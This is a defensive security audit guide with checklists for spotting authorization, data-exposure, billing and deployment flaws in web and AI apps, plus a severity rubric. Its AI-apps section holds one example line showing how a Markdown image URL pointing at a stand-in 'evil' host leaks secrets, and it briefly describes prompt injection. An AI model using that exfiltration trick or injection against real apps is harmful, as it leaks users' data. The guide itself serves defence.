# Review lenses: what the scanner can't see

The scanner finds patterns in lines. The bugs that sink apps usually live between lines:
a role that is stored but never checked, a function that trusts its caller, a control that
silently turns itself off. In audits of real open-source apps (Lovable/Supabase apps, SaaS
starters, AI chat apps, FastAPI templates) almost every serious finding came from reading
code with one of these lenses — not from the scanner.

Use the lenses that match the stack. Each item is a question to answer by reading code, with
where to look.

Contents: Before you start · Universal lenses · Supabase / Firebase (BaaS) · Next.js ·
Express / Node · FastAPI / Django / Flask · Billing (Stripe and similar) · Accounts and
invitations · AI apps (chat, RAG, agents) · Deployment and CI · Severity rubric

---

## Before you start

- **Find what actually runs.** Repos often hold a dead second stack (an old `backend/`,
  a prototype API). Check deploy config, `package.json` scripts, Dockerfiles, `vercel.json`,
  `supabase/config.toml`. Report dead code separately: low risk, but delete it (FD29).
- **Treat a downloaded repo as untrusted.** Read it; don't install, build or run it. The
  scanner only reads text, so it's safe to run; `--online` sends dependency names to the
  npm/PyPI registries — use it only when that's acceptable.
- **Read the auth helper first.** Every other lens depends on how "who is calling" is
  answered (session, JWT, proxy header, Supabase `auth.uid()`).

## Universal lenses

1. **Object-level authorization (BOLA, FD01).** For every route that takes an ID: is the
   object loaded *through* the caller's ownership or membership? Check child objects too:
   `/projects/:p/tasks/:t` must check that task `t` belongs to project `p` *and* that the
   caller can see `p`.
2. **Function-level authorization (BFLA, FD32).** Roles and flags (`role`, `isAdmin`,
   `owner`) are stored — are they *checked* on the server for every privileged action
   (remove member, change plan, open billing portal, delete team, admin pages, server
   actions)? "Roles stored but never enforced" is common in starters.
3. **Excessive data exposure (FD33).** Does any response, server component prop or
   `select()` send whole rows to the client? Look for `passwordHash`, tokens, internal notes,
   other users' emails or phone numbers in API output or hydrated page data.
4. **Fail-open controls (FD37).** Does a limiter, auth check or quota silently do nothing
   when Redis, an env var or a feature flag is missing? (`if (!redis) return next()`.) In
   production a missing dependency must fail closed or refuse to start.
5. **Dev switches (FD36).** Can an env value (`ENV=development`, `DEBUG`, `SKIP_AUTH`) mount
   unauthenticated routes, weaken secret checks or expose docs/admin panels? Is that value
   safe by default?
6. **Limits on every input.** Page size (`limit` without a maximum — FastAPI `limit: int =
   100` with no `le=`), upload size, text length sent to paid models, array lengths.
7. **Sync work on the hot path.** `bcrypt.hashSync`, large `JSON.parse`, PDF parsing or image
   resizing inside request handlers block a Node event loop for everyone.

## Supabase / Firebase (browser talks to the database)

The client is the attacker's client. Every table, view, function, storage bucket and edge
function reachable with the anon key is public API.

- **RLS everywhere it's reachable:** every table in exposed schemas has RLS enabled in the
  *latest* migration state (a later migration may disable it or recreate the table).
- **Policies that look scoped but aren't:** `using (true)` on anything private; `select`
  policies that expose columns like phone, email, tokens; **UPDATE policies without column
  limits** — a user who may update "their own profile" can set `is_admin`, `credits`,
  `has_badge`, `plan` on it. Privileged columns belong in a separate table or behind a
  `WITH CHECK` / column-level grant / trigger.
- **Grants:** `grant all on all tables/routines in schema public to anon` exposes every
  function; check what anon and authenticated can execute.
- **`security definer` functions:** callable by whom? Do they set `search_path`? Do they
  re-check `auth.uid()` before acting on someone else's data?
- **Edge functions:** `verify_jwt = false` in `supabase/config.toml` means anyone can call
  them. A function that uses the service-role key must authenticate the caller itself
  (`auth.getUser(token)`) and check permissions — otherwise it is an open admin API
  (mass email, paid uploads, notifications to any user).
- **Storage:** policies on `storage.objects` must compare the object path or owner with
  `auth.uid()` for insert/update/delete, not just "is logged in"; private buckets for private
  files.
- **Triggers on auth:** `handle_new_user` redefined across migrations — read only the last
  definition; check default role and that it can't be influenced by user metadata.
- **Admin API paging:** `auth.admin.listUsers()` returns a page (≈50 by default); loops that
  "email everyone" silently stop there. Edge functions have execution time limits: fan-out
  belongs in a queue.
- **Firebase:** rules require `request.auth` and match the document owner; time-limited
  "test mode" rules are still open until they expire. Test rules with the emulator.

## Next.js (App Router)

- **Server actions and route handlers are public endpoints.** Each one authenticates and
  authorizes itself; middleware is not authorization (it can be skipped by matchers and was
  bypassable in past versions).
- **Data passed to client components is public**, even if the UI doesn't render it.
- **Return URLs and callbacks** (`/api/.../checkout?session_id=`, OAuth callbacks, magic
  links) must not log someone in or grant something just because the URL was visited: verify
  the session belongs to the current user, or do the work in the webhook.
- **`NEXT_PUBLIC_*`** values are in the bundle. **`unstable_cache` / `fetch` caching** must
  not share user-specific data across users.
- **Canary / pre-release framework versions** pinned in production dependencies.

## Express / Node

- Async errors in Express 4 crash or hang without a wrapper; one central error handler.
- `express.json()` before a webhook route breaks signature verification (needs raw body).
- `trust proxy` behind a load balancer, or rate limits and secure cookies misbehave.
- Session store, cookie flags (`httpOnly`, `secure`, `sameSite`), `SESSION_SECRET` required at
  startup.

## FastAPI / Django / Flask

- **FastAPI:** dependencies (`Depends(get_current_user)`) on every router that needs them;
  `response_model` excludes secrets; `limit`/`skip` bounded with `Query(le=...)`; sync DB calls
  inside `async def` block the loop; SQLModel/SQLAlchemy `ForeignKey` columns need
  `index=True` on Postgres.
- **Django:** `DEBUG`, `ALLOWED_HOSTS`, `SECRET_KEY` from env; querysets in views filtered by
  `request.user`; `select_related`/`prefetch_related` on list views; DRF permission classes
  and pagination set globally.
- **Flask:** `app.run(debug=True)` and the Werkzeug debugger never in production;
  `SECRET_KEY` from env; CSRF on forms.
- **Workers:** gunicorn/uvicorn workers × pool size per worker × instances must fit the
  database's connection limit (Postgres defaults to 100).

## Billing (Stripe and similar)

- Signature verified on the raw body; events deduplicated by event ID **and** fulfillment
  unique by the business key (checkout session, payment intent, invoice), because two
  different events can describe the same purchase.
- Customer ↔ account link created server-side (in checkout creation or the webhook), not
  when the browser lands on a success page — users close tabs.
- All subscription statuses handled (`trialing`, `active`, `past_due`, `unpaid`,
  `incomplete`, `canceled`); plan derived from the price/product ID, not from names.
- Price IDs come from a server-side allow-list; one active subscription per account (guard
  double checkout); trials granted once.
- Billing portal and plan changes restricted to owners/admins (FD32).
- Account deletion cancels subscriptions and removes personal data as promised.

## Accounts and invitations

- Email normalized (lowercase/trim) and **unique** at the database level.
- Email verification before free credits or trust; password reset exists and tokens expire.
- Invitations: random unguessable token or bound to a verified email, expiry, single use,
  works for existing users, role assigned server-side, revocable.
- Removing a member revokes access everywhere: sessions, API keys, queued jobs, shared
  links, realtime subscriptions.
- Guest/anonymous accounts: free allowances per guest are a cost bypass if creating a guest
  is one unauthenticated request — rate limit guest creation per IP/device.
- Long-lived tokens in `localStorage` with no revocation: prefer short sessions + refresh.

## AI apps (chat, RAG, agents)

- **Cost model:** who can trigger a model call (guests?), per-user and global budgets
  reserved *before* the call, `maxOutputTokens` on every call (including calls inside tools
  and sub-agents), bounded input (history truncation/summarization — history re-sent every
  turn grows cost quadratically), usage and cost recorded per user.
- **Streaming:** platform time limits (serverless functions cut streams); is the partial
  answer persisted, or lost? Is the user charged for an answer they never got?
- **Rendering:** model output rendered as Markdown/HTML through a sanitizer; image URLs in
  model output can be used for SSRF or data exfiltration (`![](https://evil/?q=secret)`).
- **Tools:** each tool runs with the *caller's* permissions, validates its arguments as
  untrusted input, and irreversible actions need confirmation (OWASP LLM06).
- **RAG:** chunks carry tenant/ACL metadata and retrieval filters by the caller *before*
  results reach the prompt; revoking access or deleting a document removes it from the index
  and caches.
- **Prompt injection:** content from users, documents, web pages and tool results can't
  change what the model is allowed to do — the boundary is permissions, not prompt wording.

## Deployment and CI

- Admin tools (Adminer, pgAdmin, mongo-express, Flower, Bull Board) and database ports not
  published on public interfaces in production compose files.
- `.env` files: not tracked; real secrets only in the platform's secret store; placeholder
  values (`changethis`) rejected at startup in production.
- Migrations run once per deploy by the pipeline — not on every container start and not
  inside `next build`.
- CI and preview deployments don't use production secrets or databases; end-to-end tests
  never run against production.
- Backups enabled and one restore rehearsed; logs shipped somewhere you can search.

## Severity rubric for reports

| Severity | Meaning | Examples |
|---|---|---|
| **Critical** | Exploitable now by an anonymous or ordinary user; data leak, account takeover or money loss | open RLS on private data, unsigned webhook granting credits, URL that logs you in as someone else |
| **High** | Exploitable by a logged-in user, or certain to break under expected load/growth | BFLA on member removal, credits race, sessions in memory with 2 instances planned |
| **Medium** | Needs a precondition, or hurts at 10× | missing FK index on hot path, no rate limit on login, fail-open limiter |
| **Low** | Hygiene, defense in depth, maintainability | dead code, missing ADR, unpinned dependency |

Always add a **coverage line** to an audit: what was read, what the scanner covered, and
what could not be verified (deployed config, provider dashboards, live database state).
